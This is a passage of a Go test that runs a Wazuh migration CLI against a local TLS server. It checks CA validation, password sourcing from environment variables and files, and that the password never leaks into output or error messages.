	if cert == nil {
		t.Fatal("tls test server missing certificate")
	}
	caPath := filepath.Join(dir, "wazuh-ca.pem")
	dimWriteFile(t, caPath, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: cert.Raw}), 0o600)

	code, out, errOut := h.run("migrate", "wazuh", "--url", srv.URL, "--user", "admin", "--password-env", "WAZUH_TEST_PASSWORD", "--ca-file", caPath, "--json")
	if code != 0 {
		t.Fatalf("online migrate code=%d err=%q out=%q", code, errOut, out)
	}
	requireValidJSON(t, out)
	if strings.Contains(out, password) || strings.Contains(errOut, password) {
		t.Fatalf("password leaked in output")
	}
	var res struct {
		Coverage wazuh.CoverageSummary `json:"coverage"`
	}
	if err := json.Unmarshal([]byte(out), &res); err != nil {
		t.Fatalf("decode online migrate: %v", err)
	}
	if res.Coverage.SupportedLinux != 1 || res.Coverage.LinuxReady != 1 {
		t.Fatalf("unexpected online coverage: %+v", res.Coverage)
	}
	mu.Lock()
	gotAuthCalls, gotAgentCalls, gotAuthOK := authCalls, agentCalls, authOK
	mu.Unlock()
	if gotAuthCalls != 1 || gotAgentCalls != 1 || !gotAuthOK {
		t.Fatalf("wazuh requests auth=%d agents=%d authOK=%t", gotAuthCalls, gotAgentCalls, gotAuthOK)
	}

	wrongCA, _ := writeTestCertificate(t)
	code, out, errOut = h.run("migrate", "wazuh", "--url", srv.URL, "--user", "admin", "--password-env", "WAZUH_TEST_PASSWORD", "--ca-file", wrongCA, "--json")
	if code == 0 {
		t.Fatalf("online migrate with wrong CA succeeded")
	}
	if strings.Contains(out, password) || strings.Contains(errOut, password) {
		t.Fatalf("password leaked on TLS failure")
	}

	code, out, errOut = h.run("migrate", "wazuh", "--url", srv.URL, "--user", "admin", "--password-env", "WAZUH_TEST_PASSWORD", "--json")
	if code == 0 {
		t.Fatalf("online migrate without CA succeeded against private CA")
	}
	if strings.Contains(out, password) || strings.Contains(errOut, password) {
		t.Fatalf("password leaked on missing CA failure")
	}

	passwordPath := filepath.Join(dir, "password.txt")
	dimWriteFile(t, passwordPath, []byte(password+"\n"), 0o600)
	code, out, errOut = h.run("migrate", "wazuh", "--url", srv.URL, "--user", "admin", "--password-file", passwordPath, "--ca-file", caPath, "--json")
	if code != 0 {
		t.Fatalf("password-file migrate code=%d err=%q out=%q", code, errOut, out)
	}
	if strings.Contains(out, password) || strings.Contains(errOut, password) {
		t.Fatalf("password leaked from password file")
	}

	multiPath := filepath.Join(dir, "multi.txt")
	dimWriteFile(t, multiPath, []byte(password+"\nsecond\n"), 0o600)
	code, _, errOut = h.run("migrate", "wazuh", "--url", srv.URL, "--user", "admin", "--password-file", multiPath, "--ca-file", caPath)
	if code == 0 || !strings.Contains(errOut, "single line") {
		t.Fatalf("multiline password file code=%d err=%q", code, errOut)
	}
	if strings.Contains(errOut, password) {
		t.Fatalf("password leaked in multiline error")
	}

	code, out, errOut = h.run("migrate", "wazuh", "--url", srv.URL, "--user", "admin", "--password-env", "WAZUH_MISSING_PASSWORD_ENV", "--ca-file", caPath, "--json")
	if code == 0 {
		t.Fatalf("missing password env succeeded")
	}
	if strings.Contains(errOut, password) {
		t.Fatalf("password leaked in missing env error")
	}
}
